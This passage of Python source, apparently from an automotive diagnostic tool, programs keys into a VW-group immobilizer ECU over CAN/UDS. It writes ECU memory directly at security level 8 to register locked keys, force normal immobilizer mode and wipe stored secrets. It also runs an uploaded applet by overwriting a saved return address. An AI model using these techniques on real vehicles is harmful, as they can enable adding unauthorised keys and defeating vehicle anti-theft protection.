            if len(r67_raw) != 37 or r67_raw == bytearray(b"\xaa" * 37):
                return False
            cur_allowed = r67_raw[0x20]
            cur_learned = r67_raw[0x21] & 0x0F
            if not (1 <= cur_allowed <= 8) or cur_learned >= cur_allowed:
                return False
            for slot in range(cur_learned):
                if bytes(r67_raw[slot * 4 : (slot + 1) * 4]) == key_le:
                    return True
            r67_raw[cur_learned * 4 : (cur_learned + 1) * 4] = key_le
            new_learned = cur_learned + 1
            r67_raw[0x21] = (r67_raw[0x21] & 0xF0) | (new_learned & 0x0F)
            r67_raw[0x23] = 0x00  # clear failed-UHF slot mask set by aborted Job 8 so B128B00 does not latch
            fpke_write_memory_0x3d(link, r67_base, bytes(r67_raw))
            with contextlib.suppress(Exception):
                fpke_write_memory_0x3d(link, flag_addr, b"\x00")
                fpke_write_memory_0x3d(link, s0_addr, b"\x00" * 32)
            reporter.warning(tr("can.fpke.own_locked_0x9911_key_registered_eel67", coil_id=clean_id))
            return True
        finally:
            with contextlib.suppress(Exception):
                link.request_uds(b"\x10\x03", 0x50, timeout=2.0)
    except OwnLockedKeyMissingSyncError:
        raise
    except Exception:
        return False


def fpke_start_relearn_existing_keys_mode3(
    link: FpkeCanLink,
    *,
    kc_hex: str,
    allowed_keys: int,
    sl7_key: bytes | str | None = None,
    expected_fd11_id: str | None = None,
    reporter: OperationReporter = NULL_REPORTER,
) -> dict[str, Any]:
    """Enter ODIS WFS5 `Mode 3` (`Job 6` + `Job 8`) via `2E 02E1 <MAC> 01 <N>` to re-learn existing locked vehicle keys.

    Unlike `2E 02F7` (`Mode 2 -> Mode 4/5`, `Job 7` + `Job 9`), which unconditionally attempts to overwrite `Slot A/B`
    (`lf_op 0x19/0x1A`) and therefore fails with `7F 2E 25` on already-bound keys whose `Slot A/B` pages `0x070..0x07F`
    are hardware-write-locked (`0xBB11`), `Mode 3` (`Job 6` + `Job 8`):
      - Authenticates with `K_c` + `DID 0x02E0` 4-byte challenge `R` (no `S0 / S1` needed beforehand).
      - Reads `Slot A` & `Slot B` read-only (`states 0x14..0x19`, `lf_op 0x05/0x06`) without touching `0x070..0x07F`.
      - Commands each keyfob MCU over 125 kHz LF (`Job 8`, `0x081` + `0x22`) to snapshot its live 24-bit UHF Rolling
        Counter and 32-bit UHF Serial ID into `EEL 0x006A` for `09 BCM` FFB adaptation.
    """
    from contitool.core.fpke import build_fpke_02e1_request

    if not (1 <= int(allowed_keys) <= 8):
        raise ValueError(f"allowed_keys must be in 1..8, got {allowed_keys}")
    kc_clean = "".join(kc_hex.split())
    if len(kc_clean) != 32:
        raise ValueError(tr("core.fpke.current_kc_must_be_16_bytes"))
    kc = bytes.fromhex(kc_clean)
    if kc in (b"\xff" * 16, b"\x00" * 16, b"\xaa" * 16):
        raise ValueError(tr("core.fpke.refusing_build_02f7_blank_erased_sentinel_current"))

    _enter_coil_session_1003(link, timeout=2.0)
    st_02ef = _read_coil_did(link, 0x02EF, 6)
    if st_02ef[1] > 0:
        raise RuntimeError(tr("can.fpke.class_1_02e1_01_lockout_timer_active", minutes=st_02ef[1]))

    challenge_r = _read_coil_did(link, 0x02E0, 4)[:4]

    prev_saved_flags = getattr(link, "_saved_coil_key_flags", None)
    prev_learn_mode = getattr(link, "_active_coil_learn_mode", None)
    prev_coil_kc = getattr(link, "_active_coil_kc", None)
    link._saved_coil_key_flags = None
    link._active_coil_learn_mode = 3
    link._active_coil_kc = kc
    link._coil_progress = None

    req = build_fpke_02e1_request(0x01, int(allowed_keys), kc=kc, challenge_r=challenge_r)
    reporter.info(tr("can.fpke.opening_odis_mode3_relearn_2e_02e1_01", allowed_keys=allowed_keys))

    own_0x9911_recovered = False
    mode3_committed = False
    try:
        link.request_uds(req, 0x6E, timeout=12.0)
        mode3_committed = True
    except UdsNegativeResponse as exc:
        if exc.sid == 0x2E and exc.nrc == 0x25:
            # Firmware `0x0013A6E4` already entered `Mode 3` (`allowed_keys = N, learned = 0`) before polling Key #1.
            diag_poll = _poll_after_coil_rejection(link, exc, reporter)
            if diag_poll.get("mode_family") == 3:
                mode3_committed = True
                with contextlib.suppress(RuntimeError):
                    link._coil_progress = confirm_open(diag_poll, allowed_keys, first_registered=False)
                    link._coil_attempt_uncertain = False
            coil_id = diag_poll.get("coil_key_id")
            tp_locked = bool(diag_poll.get("transponder_locked"))
            tp_known = bool(diag_poll.get("transponder_known"))
            tp_var_ok = bool(diag_poll.get("transponder_var_ok"))
            if not coil_id and diag_poll.get("mode_family") == 3:
                link._coil_progress = confirm_open(diag_poll, allowed_keys, first_registered=False)
                link._coil_attempt_uncertain = False
                msg_wait = tr(
                    "can.fpke.odis_mode3_opened_waiting_first_key",
                    allowed_keys=allowed_keys,
                )
                reporter.success(msg_wait)
                return {
                    "ok": True,
                    "mode": 3,
                    "summary": msg_wait,
                    "allowed_keys": int(allowed_keys),
                    "learned_keys": diag_poll["learned_keys"],
                    "remaining_keys": diag_poll["remaining_keys"],
                    "learned_key_ids": diag_poll["learned_key_ids"],
                    "own_locked_0x9911_recovered": False,
                    "poll": diag_poll,
                }
            if coil_id and tp_locked and not tp_known:
                try:
                    registered = _register_own_locked_0x9911_key_in_eel67(
                        link,
                        coil_id,
                        kc_hex=kc_clean,
                        sl7_key=sl7_key,
                        expected_fd11_id=expected_fd11_id,
                        tp_var_ok=tp_var_ok,
                        reporter=reporter,
                    )
                except OwnLockedKeyMissingSyncError as sync_exc:
                    raise OwnLockedKeyMissingSyncError(str(sync_exc)) from exc
                if registered:
                    own_0x9911_recovered = True
                    mode3_committed = True
                elif tp_var_ok:
                    raise RuntimeError(
                        tr("can.fpke.mode3_own_locked_0x9911_needs_direct_access", coil_id=coil_id)
                    ) from exc
                else:
                    raise RuntimeError(
                        tr("can.fpke.key_learning_lf_coil_rejected_nrc_0x25_2", coil_id=coil_id)
                    ) from exc
            elif coil_id and not tp_locked:
                raise RuntimeError(
                    tr("can.fpke.mode3_blank_key_rejected_use_1a", coil_id=coil_id)
                ) from exc
            else:
                raise RuntimeError(
                    tr("can.fpke.key_learning_lf_coil_rejected_nrc_0x25_4")
                ) from exc
        else:
            raise
    finally:
        if not mode3_committed:
            link._saved_coil_key_flags = prev_saved_flags
            link._active_coil_learn_mode = prev_learn_mode
            link._active_coil_kc = prev_coil_kc

    poll = fpke_coil_poll_transponder(link, reporter=reporter)
    link._coil_progress = confirm_open(poll, allowed_keys, first_registered=True)
    link._coil_attempt_uncertain = False
    learned = poll["learned_keys"]
    rem = poll["remaining_keys"]
    ids_str = ", ".join(poll["learned_key_ids"]) if poll["learned_key_ids"] else (poll["coil_key_id"] or "—")
    msg_key = (
        "can.fpke.odis_mode3_opened_first_key_relearned_no_uhf"
        if own_0x9911_recovered
        else "can.fpke.odis_mode3_opened_first_key_relearned"
    )
    msg = tr(
        msg_key,
        learned=learned,
        allowed_keys=allowed_keys,
        rem=rem,
        ids_str=ids_str,
    )
    if own_0x9911_recovered:
        reporter.warning(msg)
    else:
        reporter.success(msg)
    return {
        "ok": True,
        "mode": 3,
        "summary": msg,
        "allowed_keys": int(allowed_keys),
        "learned_keys": learned,
        "remaining_keys": rem,
        "learned_key_ids": poll["learned_key_ids"],
        "coil_key_id": poll["coil_key_id"],
        "own_locked_0x9911_recovered": own_0x9911_recovered,
        "poll": poll,
    }


def fpke_learn_next_key_on_coil(
    link: FpkeCanLink,
    *,
    param: int = 0x01,
    kc_hex: str = "",
    sl7_key: bytes | str | None = None,
    expected_fd11_id: str | None = None,
    reporter: OperationReporter = NULL_REPORTER,
) -> dict[str, Any]:
    """Step 2 of LF coil key learning: send `2E 02E1 00 00 40 <param>` (default `40 01`, ODIS stepped LF coil trigger)."""
    from contitool.core.fpke import build_fpke_02e1_request

    reporter.check_cancelled()
    if getattr(link, "_coil_attempt_uncertain", False):
        raise RuntimeError(tr("can.coil.check_session"))
    previous = getattr(link, "_coil_progress", None)
    mode = getattr(link, "_active_coil_learn_mode", None)
    if previous is None:
        # Allow CLI / resumed sessions where the cluster is already in learning mode without pre-seeding link state.
        pre_poll = fpke_coil_poll_transponder(link, reporter=NULL_REPORTER)
        if not pre_poll.get("ok") or pre_poll.get("mode_family") not in (2, 3) or not pre_poll.get("remaining_keys"):
            raise RuntimeError(tr("can.coil.check_session"))
        previous = checked_progress(pre_poll)
        link._coil_progress = previous
        if mode not in (2, 3, 5):
            mode = 5 if pre_poll.get("mode_family") == 3 else 2
            link._active_coil_learn_mode = mode
    if not previous.remaining or mode not in (2, 3, 5):
        raise RuntimeError(tr("can.coil.check_session"))
    # Keep the last confirmed list for the final comparison even on a timeout.
    link._coil_attempt_uncertain = True
    _enter_coil_session_1003(link, timeout=2.0)
    req = build_fpke_02e1_request(0x40, param & 0xFF)
    reporter.info(
        tr("can.fpke.starting_key_learning_stock_lf_coil_2e")
    )
    own_0x9911_recovered = False
    try:
        link.request_uds(req, 0x6E, timeout=12.0)
    except UdsNegativeResponse as exc:
        if exc.sid == 0x2E and exc.nrc == 0x25:
            diag_poll = _poll_after_coil_rejection(link, exc, reporter)
            # Clean UDS rejection with confirmed unchanged progress: allow immediate retry (e.g. after adjusting key position).
            with contextlib.suppress(RuntimeError):
                if checked_progress(diag_poll) == previous:
                    link._coil_attempt_uncertain = False
            coil_id = diag_poll["coil_key_id"]
            tp_locked = diag_poll["transponder_locked"]
            tp_known = diag_poll["transponder_known"]
            tp_var_ok = diag_poll["transponder_var_ok"]
            if coil_id and tp_locked and not tp_known and getattr(link, "_active_coil_learn_mode", None) == 3:
                try:
                    registered = _register_own_locked_0x9911_key_in_eel67(
                        link,
                        coil_id,
                        kc_hex=kc_hex,
                        sl7_key=sl7_key,
                        expected_fd11_id=expected_fd11_id,
                        tp_var_ok=tp_var_ok,
                        reporter=reporter,
                    )
                except OwnLockedKeyMissingSyncError as sync_exc:
                    raise OwnLockedKeyMissingSyncError(str(sync_exc)) from exc
                if registered:
                    own_0x9911_recovered = True
                elif tp_var_ok:
                    raise RuntimeError(
                        tr("can.fpke.mode3_own_locked_0x9911_needs_direct_access", coil_id=coil_id)
                    ) from exc
                else:
                    raise RuntimeError(
                        tr("can.fpke.key_learning_lf_coil_rejected_nrc_0x25_2", coil_id=coil_id)
                    ) from exc
            elif coil_id and tp_locked and tp_var_ok and not tp_known:
                if getattr(link, "ecu_kind", "") == "kombi":
                    from contitool.can.kombi import _kombi_probe_own_locked_key_missing_sync

                    if _kombi_probe_own_locked_key_missing_sync(
                        link,
                        sl7_key=sl7_key,
                        expected_fd11_id=expected_fd11_id,
                        reporter=reporter,
                    ):
                        raise OwnLockedKeyMissingSyncError(
                            tr("can.fpke.key_learning_lf_coil_rejected_nrc_0x25_cs_only_no_sync", coil_id=coil_id)
                        ) from exc
                elif _fpke_probe_own_locked_key_missing_sync(link, kc_hex=kc_hex, reporter=reporter):
                    raise OwnLockedKeyMissingSyncError(
                        tr("can.fpke.key_learning_lf_coil_rejected_nrc_0x25_cs_only_no_sync", coil_id=coil_id)
                    ) from exc
                raise RuntimeError(
                    tr("can.fpke.key_learning_lf_coil_rejected_nrc_0x25_own_locked", coil_id=coil_id)
                ) from exc
            elif coil_id and tp_locked and not tp_known:
                raise RuntimeError(
                    tr("can.fpke.key_learning_lf_coil_rejected_nrc_0x25_2", coil_id=coil_id)
                ) from exc
            elif coil_id and tp_known:
                raise RuntimeError(
                    tr("can.fpke.key_learning_lf_coil_rejected_nrc_0x25_3", coil_id=coil_id)
                ) from exc
            elif not coil_id:
                raise RuntimeError(
                    tr("can.fpke.key_learning_lf_coil_rejected_nrc_0x25_4")
                ) from exc
            else:
                if getattr(link, "_active_coil_learn_mode", None) == 3:
                    raise RuntimeError(
                        tr("can.fpke.mode3_blank_key_rejected_use_1a", coil_id=coil_id)
                    ) from exc
                raise RuntimeError(
                    tr("can.fpke.key_learning_lf_coil_rejected_nrc_0x25", coil_id=coil_id)
                ) from exc
        elif exc.sid == 0x2E and exc.nrc in (0x7F, 0x22):
            diag_poll_7f: dict[str, Any] | None = None
            with contextlib.suppress(Exception):
                diag_poll_7f = fpke_coil_poll_transponder(link, reporter=reporter)
            if diag_poll_7f is not None:
                with contextlib.suppress(RuntimeError):
                    if diag_poll_7f.get("ok") and checked_progress(diag_poll_7f) == previous:
                        link._coil_attempt_uncertain = False
                mode_fam = int(diag_poll_7f.get("mode_family") or 0)
                learned_now = int(diag_poll_7f.get("learned_keys") or 0)
                rem_now = int(diag_poll_7f.get("remaining_keys") or 0)
                nrc_hex = f"0x{exc.nrc:02X}"
                if mode_fam != 3:
                    raise RuntimeError(
                        tr("can.fpke.key_learning_lf_coil_not_in_learning_mode", nrc_hex=nrc_hex)
                    ) from exc
                if rem_now == 0 and learned_now > 0 and diag_poll_7f["key_list_complete"]:
                    ids_now = ", ".join(diag_poll_7f.get("learned_key_ids") or []) or "—"
                    raise RuntimeError(
                        tr(
                            "can.fpke.key_learning_lf_coil_all_slots_filled",
                            nrc_hex=nrc_hex,
                            learned=learned_now,
                            ids_str=ids_now,
                        )
                    ) from exc
            raise
        else:
            raise
    poll = fpke_coil_poll_transponder(link, reporter=reporter)
    link._coil_progress = confirm_addition(previous, poll, mode=mode)
    link._coil_attempt_uncertain = False
    learned = poll["learned_keys"]
    rem = poll["remaining_keys"]
    ids_str = ", ".join(poll["learned_key_ids"]) if poll["learned_key_ids"] else (poll["coil_key_id"] or "—")
    msg_key = (
        "can.fpke.key_learned_via_lf_coil_own_0x9911_no_uhf"
        if own_0x9911_recovered
        else "can.fpke.key_learned_via_lf_coil_learned_learned"
    )
    msg = tr(msg_key, learned=learned, rem=rem, ids_str=ids_str)
    if own_0x9911_recovered:
        reporter.warning(msg)
    else:
        reporter.success(msg)
    return {
        "ok": True,
        "summary": msg,
        "learned_keys": learned,
        "remaining_keys": rem,
        "learned_key_ids": poll["learned_key_ids"],
        "coil_key_id": poll["coil_key_id"],
        "own_locked_0x9911_recovered": own_0x9911_recovered,
        "poll": poll,
    }


def _try_exit_learning_via_02e1_02(
    link: FpkeCanLink,
    kc_bytes: bytes | None,
    *,
    sync_channel3: bool = False,
    already_mode1_ok: bool = False,
    reporter: OperationReporter = NULL_REPORTER,
) -> tuple[bool, bool, bool]:
    """Exit `Mode 3 / 4 / 5 -> Mode 1` cleanly via ODIS `2E 02E1 <MAC> 02 <learned>`, optionally followed by `80 02` Ch 3 sync.

    Returns `(exited_via_02, synced_ch3_via_80_02, fallback_without_ch3)`.
    """
    from contitool.core.fpke import build_fpke_02e1_request

    if kc_bytes is None or len(kc_bytes) != 16 or kc_bytes in (b"\xff" * 16, b"\x00" * 16, b"\xaa" * 16):
        return False, False, False

    link.request_uds(b"\x10\x03", 0x50, timeout=2.0)
    d_02ed = _read_coil_status(link)
    cur_learned = int(d_02ed["learned_keys"])
    previous = getattr(link, "_coil_progress", None)
    if previous is not None and cur_learned != len(previous.ids):
        raise RuntimeError(tr("can.coil.finish_unconfirmed"))

    auto_exited_mode1 = (
        already_mode1_ok and int(d_02ed["life_state"]) == 2 and int(d_02ed["remaining_keys"]) == 0
    )
    if not auto_exited_mode1:
        challenge_r = _read_coil_did(link, 0x02E0, 4)[:4]

        req_02 = build_fpke_02e1_request(0x02, cur_learned, kc=kc_bytes, challenge_r=challenge_r)
        try:
            link.request_uds(req_02, 0x6E, timeout=8.0)
        except UdsNegativeResponse as exc:
            if already_mode1_ok and exc.nrc == 0x22:
                d_recheck = _read_coil_status(link)
                if int(d_recheck["learned_keys"]) != cur_learned:
                    raise RuntimeError(tr("can.coil.finish_unconfirmed")) from exc
                if int(d_recheck["life_state"]) == 2 and int(d_recheck["remaining_keys"]) == 0:
                    cur_learned = int(d_recheck["learned_keys"])
                else:
                    raise
            else:
                raise

    if not sync_channel3 or cur_learned == 0:
        return True, False, False

    try:
        link.request_uds(build_fpke_02e1_request(0x80, 0x02), 0x6E, timeout=20.0)
        return True, True, False
    except Exception:
        reporter.info(tr("common.node_0x0e_bcm_09_did_not_answer"))
        return True, False, True


def fpke_finish_coil_key_learning(
    link: FpkeCanLink,
    *,
    sync_channel3: bool = False,
    restore_key_flags: int | None = None,
    kc_hex: str = "",
    reporter: OperationReporter = NULL_REPORTER,
) -> dict[str, Any]:
    """Step 3 of LF coil key learning: finalize `mode -> 1` via `2E 02E1 80 00/01` or ODIS `Mode 3` `2E 02E1 <MAC> 02 <N>` (+ `80 02`)."""
    from contitool.core.fpke import build_fpke_02e1_request

    if not getattr(link, "via_gateway", False):
        link.start_keepalive()

    kc_bytes: bytes | None = None
    kc_clean = "".join(kc_hex.split())
    if len(kc_clean) == 32:
        with contextlib.suppress(ValueError):
            kc_bytes = bytes.fromhex(kc_clean)
    if kc_bytes is None:
        saved_kc = getattr(link, "_active_coil_kc", None)
        if isinstance(saved_kc, (bytes, bytearray)) and len(saved_kc) == 16:
            kc_bytes = bytes(saved_kc)

    # Restore KESSY key_over_can flag (0x5303 bit 7) in RAM before 80 00 flushes EEL 0x68 to DataFlash (not needed in Mode 3)
    reporter.check_cancelled()
    link._coil_attempt_uncertain = True
    saved_pair = getattr(link, "_saved_coil_key_flags", None)
    is_mode3 = getattr(link, "_active_coil_learn_mode", None) == 3
    eff_restore_flags = None if is_mode3 else (saved_pair[1] if saved_pair else restore_key_flags)
    needs_kessy_restore = eff_restore_flags is not None and bool(eff_restore_flags & 0x80)
    kessy_restored = False
    if needs_kessy_restore and eff_restore_flags is not None:
        has_l8 = link.level8_active or fpke_check_level8(link) is not None
        if not has_l8 and (not link.via_gateway or getattr(link, "gateway_burst", None) is not None):
            with contextlib.suppress(Exception):
                fpke_ensure_level8(link, wake_seconds=1.5, reporter=reporter)
                has_l8 = bool(link.level8_active or fpke_check_level8(link) is not None)
        if has_l8:
            with contextlib.suppress(Exception):
                link.request_uds(b"\x10\x60", 0x50, timeout=2.0)
                try:
                    flag_addr = (
                        saved_pair[0]
                        if (saved_pair is not None and saved_pair[0] is not None)
                        else (_detect_fpke_nvm_ram_bases(link)[1] + 0x4B)
                    )
                    cur_b = fpke_read_memory_0x23(link, flag_addr, 1)[0]
                    base_b = 0x00 if cur_b in (0xAA, 0xFF) else (cur_b & 0x3F)
                    fpke_write_memory_0x3d(link, flag_addr, bytes([base_b | (eff_restore_flags & 0xC0)]))
                    kessy_restored = True
                finally:
                    with contextlib.suppress(Exception):
                        link.request_uds(b"\x10\x03", 0x50, timeout=2.0)

    _enter_coil_session_1003(link, timeout=2.0)
    param = 0x01 if sync_channel3 else 0x00
    req = build_fpke_02e1_request(0x80, param)
    used_fallback_80_00 = False
    promoted_mode2 = False
    direct_l8_finalized = False
    exited_via_02 = False
    synced_ch3_via_80_02 = False

    def _ensure_l8_for_finish() -> bool:
        has_l8 = bool(link.level8_active or fpke_check_level8(link) is not None)
        if not has_l8 and (not link.via_gateway or getattr(link, "gateway_burst", None) is not None):
            with contextlib.suppress(Exception):
                fpke_ensure_level8(link, wake_seconds=1.5, reporter=reporter)
                has_l8 = bool(link.level8_active or fpke_check_level8(link) is not None)
        return has_l8

    def _promote_mode2_if_needed(exc: Exception) -> bool:
        nonlocal promoted_mode2
        if promoted_mode2 or not isinstance(exc, UdsNegativeResponse) or exc.nrc not in (0x7F, 0x22):
            return False
        if not _ensure_l8_for_finish():
            return False
        with contextlib.suppress(Exception):
            link.request_uds(b"\x10\x60", 0x50, timeout=2.0)
            try:
                r67_base, r68_base, _ = _detect_fpke_nvm_ram_bases(link)
                changed = False
                r67_raw = bytearray(fpke_read_memory_0x23(link, r67_base, 37))
                validate_record(r67_raw, getattr(link, "_coil_progress", None))
                if len(r67_raw) == 37 and r67_raw != bytearray(b"\xaa" * 37):
                    cur_allowed = r67_raw[0x20]
                    cur_learned = r67_raw[0x21] & 0x0F
                    r67_dirty = False
                    if 0 < cur_learned < cur_allowed <= 8:
                        r67_raw[0x20] = cur_learned
                        r67_dirty = True
                    if r67_raw[0x23] not in (0x00, 0xAA, 0xFF):
                        r67_raw[0x23] = 0x00  # clear failed-UHF slot mask so 80 00 clears B128B00
                        r67_dirty = True
                    if r67_dirty:
                        fpke_write_memory_0x3d(link, r67_base, bytes(r67_raw))
                        changed = True
                r68_tail = bytearray(fpke_read_memory_0x23(link, r68_base + 0x42, 10))
                if len(r68_tail) == 10 and r68_tail[7] in (2, 3):
                    r68_tail[7] = 0x05
                    fpke_write_memory_0x3d(link, r68_base + 0x42, bytes(r68_tail))
                    changed = True
                if changed:
                    promoted_mode2 = True
                    return True
            finally:
                with contextlib.suppress(Exception):
                    link.request_uds(b"\x10\x03", 0x50, timeout=2.0)
        return False

    def _direct_l8_exit_learning_mode() -> bool:
        """Directly finalize `immo_mode = 1` and wipe `S0/S1` in RAM at Level 8 if `2E 02E1 80 00` is rejected."""
        nonlocal direct_l8_finalized, kessy_restored
        if not _ensure_l8_for_finish():
            return False
        with contextlib.suppress(Exception):
            link.request_uds(b"\x10\x60", 0x50, timeout=2.0)
            try:
                r67_base, r68_base, r69_base = _detect_fpke_nvm_ram_bases(link)
                r67_raw = bytearray(fpke_read_memory_0x23(link, r67_base, 37))
                validate_record(r67_raw, getattr(link, "_coil_progress", None))
                if len(r67_raw) == 37 and r67_raw != bytearray(b"\xaa" * 37):
                    cur_learned = r67_raw[0x21] & 0x0F
                    r67_dirty = False
                    if 0 < cur_learned <= 8 and r67_raw[0x20] != cur_learned:
                        r67_raw[0x20] = cur_learned
                        r67_dirty = True
                    if r67_raw[0x23] not in (0x00, 0xAA, 0xFF):
                        r67_raw[0x23] = 0x00
                        r67_dirty = True
                    if r67_dirty:
                        fpke_write_memory_0x3d(link, r67_base, bytes(r67_raw))
                r68_tail = bytearray(fpke_read_memory_0x23(link, r68_base + 0x42, 10))
                if len(r68_tail) == 10:
                    if r68_tail[0] in (0xAA, 0xFF):
                        r68_tail[0] = 0x00
                    else:
                        r68_tail[0] &= ~0x01  # clear S0/S1 present bit
                    r68_tail[1:7] = b"\x00" * 6
                    r68_tail[7] = 0x01  # immo_mode := 1 (normal mode)
                    if needs_kessy_restore and eff_restore_flags is not None:
                        cur_b = r68_tail[9]
                        base_b = 0x00 if cur_b in (0xAA, 0xFF) else (cur_b & 0x3F)
                        r68_tail[9] = base_b | (eff_restore_flags & 0xC0)
                    fpke_write_memory_0x3d(link, r69_base, b"\xaa" * 32)
                    fpke_write_memory_0x3d(link, r68_base + 0x42, bytes(r68_tail))
                    kessy_restored = needs_kessy_restore
                    direct_l8_finalized = True
                    return True
            finally:
                with contextlib.suppress(Exception):
                    link.request_uds(b"\x10\x03", 0x50, timeout=2.0)
        return False

    if is_mode3 and kc_bytes is not None:
        with contextlib.suppress(UdsNegativeResponse):
            exited_via_02, synced_ch3_via_80_02, fb_no_ch3 = _try_exit_learning_via_02e1_02(
                link,
                kc_bytes,
                sync_channel3=sync_channel3,
                already_mode1_ok=True,
                reporter=reporter,
            )
            if fb_no_ch3:
                used_fallback_80_00 = True

    if not exited_via_02:
        try:
            link.request_uds(req, 0x6E, timeout=20.0 if sync_channel3 else 8.0)
        except UdsNegativeResponse as exc:
            if exc.sid != 0x2E or exc.nrc not in (0x22, 0x7F):
                raise
            with contextlib.suppress(UdsNegativeResponse):
                exited_via_02, synced_ch3_via_80_02, fb_no_ch3 = _try_exit_learning_via_02e1_02(
                    link,
                    kc_bytes,
                    sync_channel3=sync_channel3,
                    reporter=reporter,
                )
                if fb_no_ch3:
                    used_fallback_80_00 = True
            if not exited_via_02:
                if _promote_mode2_if_needed(exc):
                    try:
                        link.request_uds(req, 0x6E, timeout=20.0 if sync_channel3 else 8.0)
                    except UdsNegativeResponse as retry_exc:
                        if not sync_channel3:
                            if not _direct_l8_exit_learning_mode():
                                raise retry_exc from exc
                        else:
                            if not (isinstance(retry_exc, UdsNegativeResponse) and retry_exc.nrc in (0x7F, 0x22)):
                                reporter.info(tr("common.node_0x0e_bcm_09_did_not_answer"))
                            try:
                                link.request_uds(build_fpke_02e1_request(0x80, 0x00), 0x6E, timeout=8.0)
                                used_fallback_80_00 = True
                            except UdsNegativeResponse:
                                if not _direct_l8_exit_learning_mode():
                                    raise
                else:
                    if not sync_channel3:
                        if not _direct_l8_exit_learning_mode():
                            raise
                    else:
                        if not (isinstance(exc, UdsNegativeResponse) and exc.nrc in (0x7F, 0x22)):
                            reporter.info(tr("common.node_0x0e_bcm_09_did_not_answer"))
                        try:
                            link.request_uds(build_fpke_02e1_request(0x80, 0x00), 0x6E, timeout=8.0)
                            used_fallback_80_00 = True
                        except UdsNegativeResponse:
                            if not _direct_l8_exit_learning_mode():
                                raise

    key_crc_hex: str | None = None
    with contextlib.suppress(Exception):
        r_02fa = link.request_uds(b"\x22\x02\xfa", 0x62, timeout=2.0)
        if len(r_02fa) >= 8:
            key_crc_hex = r_02fa[4:8].hex().upper()

    poll = fpke_coil_poll_transponder(link, reporter=reporter)
    check_finish_list(getattr(link, "_coil_progress", None), poll)
    still_learning = poll.get("mode_family") in (3, "learning") or (
        poll.get("mode_family") == 2 and int(poll.get("remaining_keys") or 0) > 0
    )
    if not direct_l8_finalized and still_learning:
        if _direct_l8_exit_learning_mode():
            poll = fpke_coil_poll_transponder(link, reporter=reporter)
    if needs_kessy_restore and not kessy_restored:
        raise RuntimeError(tr("can.coil.restore_unconfirmed"))
    confirm_finish(getattr(link, "_coil_progress", None), poll)
    link._active_coil_learn_mode = None
    link._active_coil_kc = None
    link._saved_coil_key_flags = None
    link._coil_progress = None
    link._coil_attempt_uncertain = False
    msg = tr("can.fpke.key_learning_completed_mode_1_s0_s1", learned_keys=poll['learned_keys'])
    reporter.success(msg)
    return {
        "ok": True,
        "summary": msg,
        "learned_keys": poll["learned_keys"],
        "remaining_keys": poll["remaining_keys"],
        "learned_key_ids": poll["learned_key_ids"],
        "key_list_crc32": key_crc_hex,
        "exited_via_mode3_02": exited_via_02,
        "synced_channel3_via_80_02": synced_ch3_via_80_02,
        "used_fallback_80_00": used_fallback_80_00,
        "promoted_mode2": promoted_mode2,
        "direct_l8_finalized": direct_l8_finalized,
        "kessy_restored": kessy_restored,
        "poll": poll,
    }


# ────────────────────────────── DataFlash FACI Blank-Check & Writer ──────────────────────────────


def fpke_read_dflash_blank_checked(
    link: FpkeCanLink,
    *,
    offset: int = 0,
    length: int = FPKE_DFLASH_SIZE,
    cpu_dflash: bytes | None = None,
    attempts: int = 8,
    retry_delay: float = 0.15,
    reporter: OperationReporter = NULL_REPORTER,
) -> tuple[bytes, bytearray]:
    """Blank-check `[offset, offset + length)` of RV40F DataFlash via FACI `0x71` and return `(clean_slice, word_mask)`."""
    if offset < 0 or length <= 0 or offset + length > FPKE_DFLASH_SIZE or offset % 128 != 0 or length % 128 != 0:
        raise ValueError(f"Invalid DataFlash blank-check range: offset=0x{offset:X}, length=0x{length:X}")

    if cpu_dflash is not None and len(cpu_dflash) >= offset + length:
        raw_slice = bytes(cpu_dflash[offset : offset + length])
    else:
        raw_slice, _ = fpke_read_region_in_session(
            link,
            mode="direct",
            source=FPKE_DFLASH_ADDR + offset,
            length=length,
            use_stream=False,
            label="DataFlash (CPU)",
            reporter=reporter,
        )

    clean_buf = bytearray(raw_slice)
    word_mask = bytearray(length)
    prof = _refine_link_profile_from_stack(link)
    bc_payload = build_fpke_dflash_bc_applet(
        applet_entry=int(prof["applet_entry"]),
        caller_return=int(prof["caller_return"]),
        caller_r29=int(prof["caller_r29"]),
    )

    with _applet_ram_guard(
        link,
        bc_payload,
        param_size=8,
        save_result=True,
        payload_factory=lambda p: build_fpke_dflash_bc_applet(
            applet_entry=int(p["applet_entry"]),
            caller_return=int(p["caller_return"]),
            caller_r29=int(p["caller_r29"]),
        ),
    ) as guard_state:
        prof = _resolve_link_profile(link)
        app_entry = int(prof["applet_entry"])
        src_param = int(prof["source_param"])
        res_addr = int(prof["result_addr"])
        saved_ret_addr = int(prof["saved_return"])
        rel = 0
        while rel < length:
            reporter.check_cancelled()
            step_bytes = min(512, length - rel)
            groups = step_bytes // 128
            cur_off = offset + rel
            raw_res = b""
            max_bc_attempts = max(48, attempts) if attempts == 8 else max(1, attempts)
            for attempt in range(1, max_bc_attempts + 1):
                try:
                    fpke_write_memory_0x3d(link, src_param, struct.pack("<II", cur_off, groups))
                    fpke_write_memory_0x3d(link, saved_ret_addr, app_entry.to_bytes(4, "little"))
                    raw_res = fpke_read_memory_0x23(link, res_addr, FPKE_RESULT_SIZE)
                except (TimeoutError, can.CanOperationError, UnexpectedUdsResponse, UdsNegativeResponse):
                    if attempt < max_bc_attempts and getattr(link, "_fpke_fd11_recovery", None) is not None:
                        with contextlib.suppress(Exception):
                            _reenter_session_1060(link)
                        continue
                    raise
                mark = raw_res[256:260]
                if mark == b"SCAN":
                    break
                if mark == b"BUSY" and attempt < max_bc_attempts:
                    wait_busy = min(retry_delay, 0.025 + (attempt % 4) * 0.007) if attempt <= 16 else retry_delay
                    if wait_busy > 0:
                        time.sleep(wait_busy)
                    continue
                if mark == b"BUSY":
                    raise RuntimeError(
                        f"DataFlash blank-check FACI BUSY timeout (FENTRYR != 0, marker={mark.hex()}) at 0x{cur_off:04X}"
                    )
                if attempt < max_bc_attempts:
                    with contextlib.suppress(Exception):
                        _reenter_session_1060(link)
                    continue
                raise RuntimeError(f"DataFlash blank-check applet marker mismatch at 0x{cur_off:04X}: {mark.hex()}")

            for grp in range(groups):
                bits = struct.unpack_from("<I", raw_res, grp * 4)[0]
                base_rel = rel + grp * 128
                for w_idx in range(32):
                    w_pos = base_rel + w_idx * 4
                    if (bits >> w_idx) & 1 and not (
                        offset + w_pos >= FPKE_DFLASH_ICUS_OFFSET
                        and raw_slice[w_pos : w_pos + 4] == b"\xff\xff\xff\xff"
                    ):
                        word_mask[w_pos : w_pos + 4] = b"\xff\xff\xff\xff"
                    else:
